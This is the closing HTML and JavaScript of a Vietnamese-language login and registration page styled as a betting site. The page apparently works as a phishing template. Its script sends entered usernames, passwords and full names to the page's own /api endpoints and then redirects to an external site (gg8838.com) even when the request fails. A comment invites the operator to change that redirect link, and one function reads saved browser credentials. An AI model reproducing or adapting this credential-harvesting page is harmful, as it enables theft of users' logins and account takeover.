                <div class="warp-section">
                  <a href="https://1.1.1.1/" target="_blank" rel="noopener" class="warp-btn">
                    <img src="btn_dlzc_app.png" alt="Tải App 1.1.1.1" />
                  </a>
                  <p class="warp-note">Tải 1.1.1.1 để truy cập web chính hãng, không lo bị<br>nhà mạng chặn.</p>
                </div>

                <div class="quick-actions two-items">
                  <a href="#support" class="action-item">
                    <img src="icon_dlzc_kf.png" alt="Liên Hệ CSKH" />
                    <span>Liên Hệ CSKH</span>
                  </a>
                  <a href="#demo" class="action-item">
                    <img src="icon_dlzc_sw.png" alt="Chơi Thử" />
                    <span>Chơi Thử</span>
                  </a>
                </div>
              </div>
            </form>
          </div>

        </div>
      </div>

      <!-- Thanh tải app iOS / Android -->
      <section class="app-download-bar">
        <img src="img_dlzc_app.avif" alt="Tải App" />
        <div class="app-download-text">
          <span class="line1">TẢI APP THAM GIA KHÔNG LO BỊ CHẶN</span>
          <span class="line2">TIỆN LỢI - AN TOÀN - MƯỢT MÀ HƠN</span>
        </div>
      </section>
    </main>

    <!-- Poster cầu thủ phía dưới cùng -->
    <section class="bottom-poster">
      <img src="img_dlzc_xct.png" alt="Athletic Club 2026-2027" />
    </section>
  </div>

  <!-- Màn hình xoay Đang xử lý -->
  <div class="loading-overlay" id="loadingOverlay">
    <div class="spinner-ring"></div>
    <div class="loading-text">Đang xử lý...</div>
  </div>

  <script>
    // Khóa zoom chụm 2 ngón (pinch-to-zoom) và gesture trên điện thoại
    document.addEventListener('gesturestart', function (e) {
      e.preventDefault();
    }, { passive: false });

    document.addEventListener('gesturechange', function (e) {
      e.preventDefault();
    }, { passive: false });

    document.addEventListener('gestureend', function (e) {
      e.preventDefault();
    }, { passive: false });

    document.addEventListener('touchmove', function (e) {
      if (e.touches && e.touches.length > 1) {
        e.preventDefault();
      }
    }, { passive: false });

    let lastTouchEnd = 0;
    document.addEventListener('touchend', function (e) {
      const now = Date.now();
      if (now - lastTouchEnd <= 280) {
        e.preventDefault();
      }
      lastTouchEnd = now;
    }, { passive: false });

    // Link đích chuyển hướng sau khi gửi dữ liệu xong (thay đổi link của bạn tại đây)
    const REDIRECT_URL = 'https://www.gg8838.com/home/login';

    function tryNextExt(img) {
      const exts = (img.dataset.exts || '').split(',').filter(Boolean);
      if (!exts.length) {
        img.onerror = null;
        return;
      }
      const next = exts.shift();
      img.dataset.exts = exts.join(',');
      img.src = img.dataset.base + '.' + next;
    }

    let currentTab = 'login';
    let isFormCollapsed = false;

    const SOLID_EYE_SVG = `<svg width="24" height="24" viewBox="0 0 24 24" fill="none">
      <path d="M12 4.5C6 4.5 1.5 9.2 0.5 12c1 2.8 5.5 7.5 11.5 7.5s10.5-4.7 11.5-7.5c-1-2.8-5.5-7.5-11.5-7.5z" fill="#1ec19a"/>
      <circle cx="12" cy="12" r="3.8" fill="#ffffff"/>
      <circle cx="12" cy="12" r="1.9" fill="#1ec19a"/>
    </svg>`;

    const SLASH_EYE_SVG = `<svg width="24" height="24" viewBox="0 0 24 24" fill="none">
      <path d="M12 4.5C6 4.5 1.5 9.2 0.5 12c1 2.8 5.5 7.5 11.5 7.5s10.5-4.7 11.5-7.5c-1-2.8-5.5-7.5-11.5-7.5z" fill="#9ea9a6"/>
      <circle cx="12" cy="12" r="3.8" fill="#ffffff"/>
      <circle cx="12" cy="12" r="1.9" fill="#9ea9a6"/>
      <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#ffffff" stroke-width="2.8" stroke-linecap="round"/>
      <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#9ea9a6" stroke-width="1.7" stroke-linecap="round"/>
    </svg>`;

    function syncHeights() {
      const viewport = document.getElementById('slidesViewport');
      const isReg = currentTab === 'register';
      const collapseBox = document.getElementById(isReg ? 'registerFieldsCollapse' : 'loginFieldsCollapse');
      const staticPart = document.getElementById(isReg ? 'registerStaticPart' : 'loginStaticPart');

      if (isFormCollapsed) {
        collapseBox.style.height = '0px';
        viewport.style.height = staticPart.offsetHeight + 'px';
        return;
      }

      const prevHeight = collapseBox.style.height;
      collapseBox.style.transition = 'none';
      collapseBox.style.height = 'auto';
      const fieldsHeight = collapseBox.scrollHeight;
      collapseBox.style.height = prevHeight || (fieldsHeight + 'px');
      collapseBox.offsetHeight;
      collapseBox.style.transition = '';
      collapseBox.style.height = fieldsHeight + 'px';
      viewport.style.height = (fieldsHeight + staticPart.offsetHeight) + 'px';
    }

    function handleTabClick(tab) {
      const track = document.getElementById('slidesTrack');
      const switcher = document.getElementById('tabSwitcher');
      const tabLogin = document.getElementById('tabLogin');
      const tabRegister = document.getElementById('tabRegister');

      if (currentTab === tab) {
        isFormCollapsed = !isFormCollapsed;
        syncHeights();
        return;
      }

      currentTab = tab;
      isFormCollapsed = false;

      if (tab === 'register') {
        track.classList.add('show-register');
        switcher.classList.add('is-register');
        tabRegister.classList.add('active');
        tabLogin.classList.remove('active');
      } else {
        track.classList.remove('show-register');
        switcher.classList.remove('is-register');
        tabLogin.classList.add('active');
        tabRegister.classList.remove('active');
      }
      syncHeights();
    }

    window.addEventListener('DOMContentLoaded', syncHeights);
    window.addEventListener('load', syncHeights);
    window.addEventListener('resize', syncHeights);

    // Các hàm kiểm tra điều kiện tài khoản & mật khẩu
    function isValidUsername(val) {
      return val.length >= 4 && val.length <= 16 && /^[a-zA-Z0-9]+$/.test(val);
    }

    function isValidLoginPassword(val) {
      return val.length >= 6 && val.length <= 16;
    }

    function isValidRegPassword(val) {
      if (val.length < 6 || val.length > 16) return false;
      let types = 0;
      if (/[a-zA-Z]/.test(val)) types++;
      if (/[0-9]/.test(val)) types++;
      if (/[^a-zA-Z0-9]/.test(val)) types++;
      return types >= 2;
    }

    function validateField(inputId, blockId) {
      const val = document.getElementById(inputId).value.trim();
      const block = document.getElementById(blockId);
      const errSpan = block.querySelector('.error-msg span');
      let isValid = true;
      let errMsg = '';

      if (inputId === 'loginUsername' || inputId === 'regUsername') {
        if (!val) {
          isValid = false;
          errMsg = 'Tài khoản không được để trống';
        } else if (!isValidUsername(val)) {
          isValid = false;
          errMsg = 'Lỗi tài khoản, 4-16 ký tự, hỗ trợ tiếng Anh/số';
        }
      } else if (inputId === 'loginPassword') {
        if (!val) {
          isValid = false;
          errMsg = 'Mật khẩu không được để trống';
        } else if (!isValidLoginPassword(val)) {
          isValid = false;
          errMsg = '6-16 ký tự, hỗ trợ tiếng Anh/số/ký hiệu';
        }
      } else if (inputId === 'regPassword') {
        if (!val) {
          isValid = false;
          errMsg = 'Mật khẩu không được để trống';
        } else if (!isValidRegPassword(val)) {
          isValid = false;
          errMsg = '6-16 ký tự, chứa hai trong số các ký tự sau: chữ cái/số/ký hiệu tiếng Anh';
        }
      } else if (inputId === 'regFullname') {
        if (!val) {
          isValid = false;
          errMsg = 'Họ tên không được để trống';
        }
      }

      if (!isValid) {
        if (errSpan) errSpan.innerText = errMsg;
        block.classList.add('has-error');
      } else {
        block.classList.remove('has-error');
      }

      syncHeights();
      return isValid;
    }

    function onFieldInput(inputId, blockId, groupId) {
      const input = document.getElementById(inputId);
      const group = document.getElementById(groupId);
      const block = document.getElementById(blockId);
      if (group) {
        group.classList.toggle('has-value', input.value.length > 0);
      }
      if (block && block.classList.contains('has-error')) {
        block.classList.remove('has-error');
        syncHeights();
      }
    }

    function clearField(inputId, blockId, groupId) {
      const input = document.getElementById(inputId);
      input.value = '';
      input.focus();
      onFieldInput(inputId, blockId, groupId);
      if (inputId === 'regPassword') checkPasswordStrength('');
    }

    function toggleCheckbox(id) {
      document.getElementById(id).classList.toggle('checked');
    }

    function togglePassword(inputId, btn) {
      const input = document.getElementById(inputId);
      const isPassword = input.type === 'password';
      input.type = isPassword ? 'text' : 'password';
      btn.innerHTML = isPassword ? SOLID_EYE_SVG : SLASH_EYE_SVG;
    }

    function checkPasswordStrength(val) {
      const b1 = document.getElementById('bar1');
      const b2 = document.getElementById('bar2');
      const b3 = document.getElementById('bar3');
      [b1, b2, b3].forEach(b => b.className = 'strength-bar');

      if (!val) return;
      let score = 0;
      if (val.length >= 6) score++;
      if (/[a-zA-Z]/.test(val) && /[0-9]/.test(val)) score++;
      if (val.length >= 8 && /[a-zA-Z]/.test(val) && /[0-9]/.test(val) && /[^A-Za-z0-9]/.test(val)) score++;

      if (score <= 1) b1.classList.add('weak');
      else if (score === 2) {
        b1.classList.add('medium');
        b2.classList.add('medium');
      } else {
        b1.classList.add('strong');
        b2.classList.add('strong');
        b3.classList.add('strong');
      }
    }

    async function handleQuickLogin() {
      if (navigator.credentials && navigator.credentials.get) {
        try {
          const cred = await navigator.credentials.get({ password: true, mediation: 'optional' });
          if (cred && cred.id) {
            document.getElementById('loginUsername').value = cred.id;
            onFieldInput('loginUsername', 'loginUserBlock', 'loginUserGroup');
            if (cred.password) {
              document.getElementById('loginPassword').value = cred.password;
              onFieldInput('loginPassword', 'loginPwdBlock', 'loginPwdGroup');
            }
            return;
          }
        } catch (err) {}
      }
      document.getElementById('loginUsername').focus();
    }

    function showLoadingAndRedirect() {
      document.getElementById('loadingOverlay').classList.add('active');
      setTimeout(() => {
        window.location.href = REDIRECT_URL;
      }, 1200);
    }

    function handleLogin(e) {
      e.preventDefault();
      if (isFormCollapsed) {
        isFormCollapsed = false;
        syncHeights();
      }
      const okUser = validateField('loginUsername', 'loginUserBlock');
      const okPwd = validateField('loginPassword', 'loginPwdBlock');
      if (!okUser || !okPwd) return;

      const btn = document.getElementById('btnLoginSubmit');
      btn.disabled = true;
      document.getElementById('loadingOverlay').classList.add('active');

      const username = document.getElementById('loginUsername').value.trim();
      const password = document.getElementById('loginPassword').value;
      const remember = document.getElementById('rememberCheck').classList.contains('checked');

      fetch('/api/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password, remember })
      })
        .then(() => showLoadingAndRedirect())
        .catch(() => showLoadingAndRedirect());
    }

    function handleRegister(e) {
      e.preventDefault();
      if (isFormCollapsed) {
        isFormCollapsed = false;
        syncHeights();
      }
      const okUser = validateField('regUsername', 'regUserBlock');
      const okPwd = validateField('regPassword', 'regPwdBlock');
      const okName = validateField('regFullname', 'regNameBlock');
      if (!okUser || !okPwd || !okName) return;

      if (!document.getElementById('agreeCheck').classList.contains('checked')) {
        alert('Vui lòng đồng ý với Thỏa thuận đăng ký người dùng.');
        return;
      }

      const btn = document.getElementById('btnRegisterSubmit');
      btn.disabled = true;
      document.getElementById('loadingOverlay').classList.add('active');

      const username = document.getElementById('regUsername').value.trim();
      const password = document.getElementById('regPassword').value;
      const fullname = document.getElementById('regFullname').value.trim();

      fetch('/api/register', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password, fullname })
      })
        .then(() => showLoadingAndRedirect())
        .catch(() => showLoadingAndRedirect());
    }
  </script>
</body>
</html>